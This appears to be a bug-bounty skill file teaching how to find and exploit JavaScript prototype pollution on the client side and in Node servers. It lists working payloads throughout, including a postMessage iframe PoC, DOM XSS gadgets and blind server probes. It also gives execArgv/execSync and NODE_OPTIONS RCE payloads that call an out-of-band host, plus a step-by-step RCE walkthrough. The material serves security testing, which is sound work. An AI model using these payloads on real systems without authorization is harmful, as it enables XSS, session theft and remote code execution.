---
name: hunt-prototype-pollution
description: >
  Hunt JavaScript prototype pollution — client-side and server-side. Sources: URL query/fragment
  (?__proto__[x]=y), JSON body (__proto__ / constructor.prototype in JSON.parse'd input), and
  web messages (postMessage). Client sinks/gadgets: DOM XSS via polluted config, and browser-API
  gadgets — polluting fetch() request options and Object.defineProperty() descriptors. Server-side
  (Node): detect via reflected property, or blind via status-code / "json spaces" / charset
  overrides; escalate to RCE via child_process (execArgv/NODE_OPTIONS/shell, fork/execSync). Covers
  flawed-key-sanitization bypasses (recursive __pro__proto__to__, constructor.prototype) and the
  DOM Invader workflow. Use whenever untrusted input is merged into objects (Object.assign, _.merge,
  $.extend, query-string parsers) or reaches a JSON merge on a Node backend.
sources: portswigger_research, portswigger_web_security_academy, disclosed_reports
report_count: 6
---

# hunt-prototype-pollution

Prototype pollution: attacker sets a property on `Object.prototype` (via `__proto__` or
`constructor.prototype`), so EVERY object inherits it. Impact = whatever *gadget* later reads that
polluted property: DOM XSS in the browser, or RCE / auth-bypass / DoS on a Node backend. Two halves
always: a **source** (the pollution primitive) + a **gadget/sink** (code that trusts the inherited
property). Prove the chain, not just that `__proto__` sticks.

> Technique taxonomy aligns with the PortSwigger Web Security Academy prototype-pollution topic
> (cited as the technique source); payloads and methodology here are our own. Cross-refs:
> `hunt-api-misconfig` (mass-assignment sibling), `hunt-rce` (Node gadget→RCE), `hunt-dom` (DOM sinks).

## Attack-surface signals
- Client JS using `location.hash`/`search` → an object (query-string/`deparam`/`jQuery.parseParams`,
  URL→config), `Object.assign`, `$.extend(true,…)`, `_.merge`/`_.defaultsDeep`, `Object.setPrototypeOf`.
- Any endpoint that `JSON.parse`s a body then **merges** it into a config/options object (Node APIs,
  webhooks, feature-flags, import/settings endpoints).
- `postMessage` handlers that spread received data into an object without key filtering.
- Libraries historically vulnerable: lodash (<4.17.12), jQuery `$.extend`, hoek, minimist, yargs-parser,
  mongoose, and templating configs.

## SOURCES (the pollution primitive)
1. **URL query / fragment** (client):
   `?__proto__[polluted]=pp&__proto__[role]=admin`
   `#__proto__[polluted]=pp` · `?constructor[prototype][polluted]=pp`
2. **JSON body** (client OR server) — the input is `JSON.parse`'d then merged:
   `{"__proto__":{"polluted":"pp"}}` · `{"constructor":{"prototype":{"polluted":"pp"}}}`
3. **Web message (postMessage)** — NEW vs the mass-assignment view: a listener that merges
   `event.data` into an object. PoC page:
   ```html
   <iframe src="https://TARGET" onload="this.contentWindow.postMessage(
     JSON.stringify({__proto__:{polluted:'pp'}}),'*')"></iframe>
   ```
   Try both a raw object and a JSON string (handlers often `JSON.parse` the message).

## CLIENT-SIDE gadgets/sinks
- **Config-driven DOM XSS:** pollute a property the app later reads into a sink —
  `?__proto__[hitCallback]=alert(1)` (analytics-style), `__proto__[sequence]`, `__proto__[html]`,
  `__proto__[template]`, `__proto__[srcdoc]` → reaches `innerHTML`/`eval`/`setTimeout`/`Function`.
- **Browser-API gadget — `fetch()`** (NEW): pollute default request options so the app's own
  `fetch(url)` gains attacker-controlled fields — `{"__proto__":{"headers":{...}}}` or
  `{"__proto__":{"method":"POST","body":"…"}}` — to smuggle headers/body / exfiltrate via the app's
  requests. Look for `fetch(url)` calls with no explicit init object.
- **Browser-API gadget — `Object.defineProperty()`** (NEW): if code does
  `Object.defineProperty(obj,key,{value})` without passing `configurable/writable/enumerable`, those
  fall through to the (polluted) prototype — pollute `__proto__.value` / `__proto__.get` to override
  a "locked" property or install a getter that runs attacker JS.
- **DOM Invader workflow** (Burp built-in browser): enable *Prototype pollution* → it auto-finds
  sources, then *"Test property"*/*"Scan for gadgets"* enumerates exploitable sinks. Use it to
  confirm source→gadget fast, then hand-write the deterministic PoC.

## SERVER-SIDE (Node) — detect then escalate
Detection (blind-safe, no RCE): pollute, then look for a global behavior change.
- **Reflected property:** `{"__proto__":{"json spaces":10}}` → response JSON suddenly pretty-printed.
- **Status override:** `{"__proto__":{"status":555}}` → next response returns 555.
- **Charset override:** `{"__proto__":{"content-type":"application/json; charset=utf-7"}}` → charset flips.
- **"exposedHeaders"/"headers":** reflected in CORS/response headers.
Escalate to **RCE** via `child_process` gadgets once a merge sink is confirmed:
- `{"__proto__":{"shell":"node","NODE_OPTIONS":"--inspect=…","argv0":"node"}}`
- `{"__proto__":{"execArgv":["--eval=require('child_process').execSync('id')"]}}` (fork gadget)
- Confirm OOB (Collaborator/DNS) — never run destructive commands on prod.

## Bypassing flawed key sanitization
- Recursive single-pass strip of `__proto__` → `__pro__proto__to__` collapses back to `__proto__`.
- Use `constructor.prototype` when `__proto__` is blocked: `constructor[prototype][x]`.
- Dotted vs bracketed key parsers differ: try `__proto__.x`, `__proto__[x]`, and array forms.
- Deep-merge that blocks own `__proto__` key but not nested `constructor.prototype`.

## Payload quick-reference
```
# client URL
?__proto__[polluted]=pp   ?constructor[prototype][polluted]=pp   #__proto__[polluted]=pp
# JSON (client/server)
{"__proto__":{"polluted":"pp"}}
{"constructor":{"prototype":{"polluted":"pp"}}}
# server blind-detect
{"__proto__":{"json spaces":10}} | {"__proto__":{"status":555}} | {"__proto__":{"exposedHeaders":["x"]}}
# server RCE (OOB-confirm only)
{"__proto__":{"execArgv":["--eval=require('child_process').execSync('nslookup OOB.canary')"]}}
```

## Validation gate (kill the FP)
- `__proto__` "sticking" is NOT a finding. You MUST show a gadget consuming it: DOM XSS firing,
  a fetch/header actually altered, a status/charset actually changed, or OOB RCE callback.
- Client-side: prove it in a real browser (SameSite/CSP may block the sink).
- Server-side: prefer blind status/json-spaces/charset detection before any RCE attempt; RCE proven
  only via OOB canary, benign command.

## Chains
- Client PP + config sink → **DOM XSS** → session/token theft (see `hunt-xss`, `hunt-dom`).
- Client PP + `fetch()` gadget → header smuggling / CSRF-token exfil.
- Server PP + `child_process` gadget → **RCE** (see `hunt-rce` Node gadget chains).
- Server PP + auth object → privilege escalation (`__proto__.isAdmin=true` reaching an authz check).

## Worked example — server-side PP → RCE (end to end)
A concrete walkthrough of the primitives above against a Node/Express JSON API that deep-merges a
settings body (`_.merge(config, req.body)` or an equivalent recursive merge):

1. **Find a merge sink.** POST a settings/import/webhook body and look for a reflected-property tell:
   `POST /api/settings  {"__proto__":{"json spaces":10}}` → if the NEXT JSON response comes back
   pretty-printed (indented), Express is reading an inherited `json spaces` → prototype is polluted.
2. **Confirm it's a real recursive merge (not own-key only):** `{"__proto__":{"k":"inherited"},"k":"own"}`
   — only the own `k` should reflect while the inherited one is swallowed into the prototype.
3. **Stage RCE via the child_process fork gadget.** Many apps spawn a worker (`child_process.fork`,
   image/pdf/export helpers). Pollute `execArgv` so the next fork evaluates attacker code:
   ```json
   POST /api/settings
   {"__proto__":{"execArgv":["--eval=require('child_process').execSync('nslookup pp-<rnd>.oastify.com')"]}}
   ```
4. **Trigger the spawn** (hit the endpoint that forks the worker — e.g. `POST /api/export`).
5. **Confirm OOB.** A DNS hit on `pp-<rnd>.oastify.com` with a unique marker = RCE proven. Use a benign
   command (`nslookup`/`id`), never destructive, and prefer `execArgv` when `--inspect` is hardened off
   (see the Node-version caveat above).

## Related skills
- `hunt-api-misconfig` — mass assignment is the sibling class; its PP section covers the merge-sink
  server flow — this skill is the deeper, dedicated PP treatment (client browser-API gadgets +
  web-message source + sanitization bypass live here).
- `hunt-rce` — Node gadget→RCE library specifics. `hunt-dom` — DOM XSS sinks the client gadget reaches.

## Techniques From Researcher Blogs

### Server-side PP — full safe-probe catalogue
Source: https://portswigger.net/research/server-side-prototype-pollution
Extends the `json spaces`/`status`/`charset`/`exposedHeaders` probes above. Each is non-destructive
(the pollution persists for the Node process lifetime — never send destructive payloads). Fire several;
one gadget may be absent depending on the stack:
- **OPTIONS method hiding** — `{"__proto__":{"head":true}}` → the OPTIONS `Allow` response drops the HEAD method. High-signal, harmless.
- **`parameterLimit`** — `{"__proto__":{"parameterLimit":1}}` → qs/Express parses only the FIRST query param; send `?a=1&b=2` and confirm `b` disappears from reflected parsing.
- **`ignoreQueryPrefix`** — `{"__proto__":{"ignoreQueryPrefix":true}}` → a leading `?` inside a value is stripped. Low-noise; good for cache-poisoning chains.
- **Own-vs-inherited (lodash-merge confirm)** — `{"__proto__":{"k":"inherited"},"k":"own"}`; if only the own `k` reflects while the inherited one is swallowed, a vulnerable recursive merge is present.
- **Status override nuance** — pair `{"__proto__":{"status":510}}` with a request that triggers a server error; the error response returns 510 instead of its default. Status must be in the valid range.

### Server-side PP → detect + RCE setup in one shot (NODE_OPTIONS DNS probe)
Source: https://portswigger.net/research/server-side-prototype-pollution
A single payload that BOTH detects the vuln and stages RCE via a DNS hit (no command output needed):
```json
{"__proto__":{"argv0":"node","shell":"node","NODE_OPTIONS":"--inspect=YOUR.oastify\"\".com"}}
```
The doubled quotes `""` survive cross-platform shell parsing. The next child-process spawn inherits the
polluted options → Node opens an inspector toward `YOUR.oastify.com` → a Collaborator DNS interaction
confirms the vuln AND hands you a debugger port for code exec. Prefer this over blind `execArgv` when
you can watch DNS.

> **Node-version caveat.** `NODE_OPTIONS=--inspect` (and sibling inspector flags) were restricted/hardened
> in newer Node releases — a spawned child no longer always honours an inherited `--inspect` from
> `NODE_OPTIONS`, and some environments disallow it outright. So a NEGATIVE result here does NOT mean "not
> vulnerable": the prototype may still be polluted and exploitable via another gadget. Confirm the pollution
> itself with the blind safe-probes (`json spaces`/`status`/`parameterLimit`) first, then if the `--inspect`
> DNS hit doesn't fire, pivot to `execArgv`/`shell`/`argv0` fork gadgets rather than concluding the sink is safe.

### Widespread client-side gadget catalogue (named property → sink)
Source: https://portswigger.net/research/widespread-prototype-pollution-gadgets
Real in-the-wild gadgets — pollute the named property, then let the library's own code carry it to the
sink. Fingerprint the loaded analytics/tag/library scripts on the target first:
- **Google Analytics `hitCallback` → `setTimeout(cb,10)`** — `?__proto__[hitCallback]=alert(document.domain)` → DOM XSS on any page running GA.
- **Google Tag Manager `sequence` → `eval`** — `?__proto__[sequence]=alert(document.domain)-` → XSS (seen on WordPress+GTM).
- **GTM `event_callback` → `setTimeout`** — same shape as `hitCallback`.
- **Adobe Dynamic Tag Management `cspNonce` / `bodyHiddenStyle` → `innerHTML`** — pollute either → markup lands in an `innerHTML` sink.
- **Adobe DTM `trackingServerSecure` → `script.src`** — pollute to steer the loaded script's host to an attacker domain.
- **`fetch` `body` gadget** — `Object.prototype.body="x=1"`, then an app `fetch(url,{method:"POST"})` with no explicit body picks yours up → body smuggling via the app's own authenticated request.
- **`Object.defineProperty` `configurable` / `value` / `get`** — a descriptor that omits these inherits them from the polluted prototype → make a "locked" property redefinable (`configurable:true`) or install a getter that runs JS.
- **`localStorage`/`sessionStorage` property accessor** — `Object.prototype.foo='bar'` makes `localStorage.foo` (dot access, not `.getItem`) return the polluted value → poison app logic that reads storage via property access.

Methodology: DOM Invader → enable *Prototype pollution* → *Scan for gadgets* traces each polluted prop
into `innerHTML`/`eval`/`setTimeout`/`script.src` and shows the chain; hand-write the deterministic PoC after.

## Cutting-edge techniques (webhacklist.com corpus)

> Peer-voted top techniques. Fetch the URL when a technique looks directly applicable to a target.

### Class Pollution in Ruby: exploiting recursive merges (2024)
- **What:** Ruby's equivalent of prototype pollution — deep-merge into class variables/ancestors modifies behavior for all instances
- **When to use:** target runs Ruby (Rails, Sinatra) and has a deep-merge endpoint (settings update, config import, JSON merge)
- **Key insight:** Ruby's `deep_merge` or recursive hash merge into an object can pollute class-level instance variables and `@@class_variables` — the polluted property affects all instances of that class, not just the target object. Look for endpoints accepting nested JSON that merges into models/configs
- URL: https://blog.doyensec.com/2024/10/02/class-pollution-ruby.html

### GHunter: Universal Prototype Pollution Gadgets in JavaScript Runtimes (2024)
- **What:** Automated discovery of universal PP gadgets in Node.js/Deno/Bun runtimes — gadgets that exist in the runtime itself, not in app libraries
- **When to use:** any Node.js target with a server-side PP sink — these gadgets work regardless of which npm packages the app uses
- **Key insight:** runtime-level gadgets in `child_process`, `http`, `fs` modules mean that any server-side prototype pollution has a path to RCE via built-in Node.js APIs — no third-party dependency required
- URL: https://www.usenix.org/conference/usenixsecurity24/presentation/cornelissen

### Prototype Pollution in Python (2023)
- **What:** Python's equivalent — polluting class attributes via `__class__`, `__base__`, `__subclasses__()` traversal
- **When to use:** Python target (Django, Flask, FastAPI) with a recursive merge or `setattr` on user-controlled paths
- **Key insight:** `obj.__class__.__base__.__subclasses__()` traversal can reach and modify any loaded Python class; combined with Jinja2/Mako template gadgets, this achieves SSTI→RCE from a merge endpoint
- URL: https://blog.abdulrah33m.com/prototype-pollution-in-python/

### Server-side prototype pollution: Black-box detection without DoS (2023)
- **What:** PortSwigger's technique for detecting server-side PP without crashing the server — uses safe probes that cause observable but non-destructive differences
- **When to use:** any Node.js/Express target — test before attempting exploitation
- **Key insight:** pollute `json spaces` (Express prettifies JSON output), `status` (changes response code), `content-type` (changes response header) — these are non-destructive probes that confirm PP without triggering errors or DoS
- URL: https://portswigger.net/research/server-side-prototype-pollution

### Bullseye: Detecting Prototype Pollution in NPM Packages (2025)
- **What:** Automated tool to find PP-vulnerable npm packages and generate proof-of-concept exploits
- **When to use:** target's `package.json` / JS bundles reveal which npm packages are loaded — cross-reference against known PP sinks
- **Key insight:** scan the target's JS bundles for library signatures, then look up whether those specific versions have known PP sinks — many popular packages (lodash, minimist, qs, merge-deep) had PP but were patched in specific versions
- URL: https://spectrum.library.concordia.ca/id/eprint/996198/

### AST Injection: Prototype Pollution to RCE (2020)
- **What:** Pollute AST (Abstract Syntax Tree) nodes in template engines to achieve RCE — works on Pug, Handlebars, EJS
- **When to use:** target uses Pug/Handlebars/EJS templates AND has a prototype pollution sink
- **Key insight:** template engines compile templates to AST before rendering; polluting `Object.prototype.block` or `Object.prototype.type` injects attacker nodes into the AST → code execution during template compilation, not just rendering
- URL: https://blog.p6.is/AST-Injection/

### Silent Spring: Prototype Pollution to RCE in Node.js (2022)
- **What:** Systematic analysis of PP→RCE gadgets in Node.js core and npm ecosystem — found 11 universal RCE gadgets
- **When to use:** any confirmed server-side PP in Node.js — use these gadgets to escalate to RCE
- **Key insight:** `child_process.spawn/exec/fork` options (`shell`, `env`, `NODE_OPTIONS`), `require()` options, and `vm` module options all inherit from Object.prototype — polluting these gives RCE through Node.js's own APIs
- URL: https://arxiv.org/abs/2207.11171
